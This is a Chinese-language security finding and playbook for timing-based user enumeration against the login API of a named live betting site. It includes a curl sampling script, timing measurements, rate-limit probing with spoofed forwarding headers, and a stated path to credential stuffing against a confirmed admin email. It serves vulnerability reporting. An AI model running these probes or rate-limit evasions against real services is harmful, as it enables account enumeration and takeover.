# Laravel 登录接口计时侧信道用户枚举（含 IP 级限速语义）

实例：https://crownixbet.com/api/v1/auth/login（Laravel Sanctum）
来源：task#240 / finding_id=3325（verified / confirmed / medium）

## 1. 原理

Laravel 典型写法：先按 email 查用户，查到才做 `Hash::check()`（bcrypt，成本高）。
用户不存在时**短路返回**，于是两个分支的 wall time 差一个 bcrypt。

- 响应体完全相同 → 文案/长度层面无枚举差异（很多站会做到这一步）
- 但耗时差 ~2x → 仍然可枚举

## 2. 实测数据

| 组 | n | min | med | mean | max |
|---|---|---|---|---|---|
| EXIST（3 个真实邮箱） | 20 | 0.458 | **0.540** | 0.614 | 0.886 |
| NONE（不存在邮箱） | 20 | 0.230 | **0.267** | 0.308 | 0.599 |

- 中位比值 **1.95x**；第二轮 max(NONE)=0.319 < min(EXIST)=0.497 → 完全分离
- 顺序反转后差异方向不变（排除「第 N 发变慢」的采集偏差）
- 响应体：`422` / 114B
  `{"message":"Invalid email or password credentials.","errors":{"email":["Invalid email or password credentials."]}}`
  两组 sha256 前缀同为 `e13a847556896dd9`

## 3. 采样脚本要点

```bash
call(){ curl -sS --noproxy '*' -o /dev/null -D h.tmp \
  -w "%{http_code}|%{time_total}\n" \
  -X POST "$T/api/v1/auth/login" -H "User-Agent: $UA" \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  --data "{\"email\":\"$1\",\"password\":\"WrongPass!2026#zz\"}"; }
```
- 交错采样（EXIST/NONE 交替），各 ≥8 发，间隔 6s
- 至少做一次**顺序反转**对照
- 记录每发的 `http_code|time_total` 与响应 size/sha256

## 4. 限速语义（决定可持续性）

```
x-ratelimit-limit: 10
x-ratelimit-remaining: 9..0
第 11 发 → HTTP 429, 39B {"message":"Too Many Attempts."}
retry-after: 12
x-ratelimit-reset: <unix>
```
- 窗口 ≈ 60s，计数**按源 IP 跨邮箱共享**（owner/自有/不存在三邮箱共用同一 remaining）
- `X-Forwarded-For` / `X-Real-IP` 伪造**不**重置计数
- `CF-Connecting-IP` 被 Cloudflare 直接 403（error code: 1000）
- 无账号级锁定：owner 邮箱累计 19 次失败仍返回标准 422
- ⇒ 单 IP 约 600 次/小时，可做慢速枚举/凭据填充；换出口 IP 可线性放大

## 5. 判据与证伪

成立需同时满足：
1. 两组响应体逐字节相同（否则走文案判据，不需要计时）；
2. 中位比值 ≥1.5x，且两组分布基本不重叠；
3. 顺序反转后方向不变，换第二个真实账号仍成立。

**证伪**：两组中位差 <20% 且方差大于组间差 ⇒ 该侧信道不成立（可能是恒定耗时或代理污染）。

## 6. 失败常见原因

- 走 mitm/平台代理采集 `time_total` → 本地链路抖动吃掉 bcrypt 差
- 采样太少（2~3 发）→ 单次抖动决定结论
- 429 响应被计入统计 → 污染中位数
- 目标把哈希校验放在查询之前（或统一 dummy hash）→ 真的没有侧信道

## 7. 危害

- 批量枚举平台注册用户（本次确认 owner 超管邮箱存在于用户表）
- 枚举结果可直接喂给定向弱口令验证（配合无锁定的 10 次/60s 限速）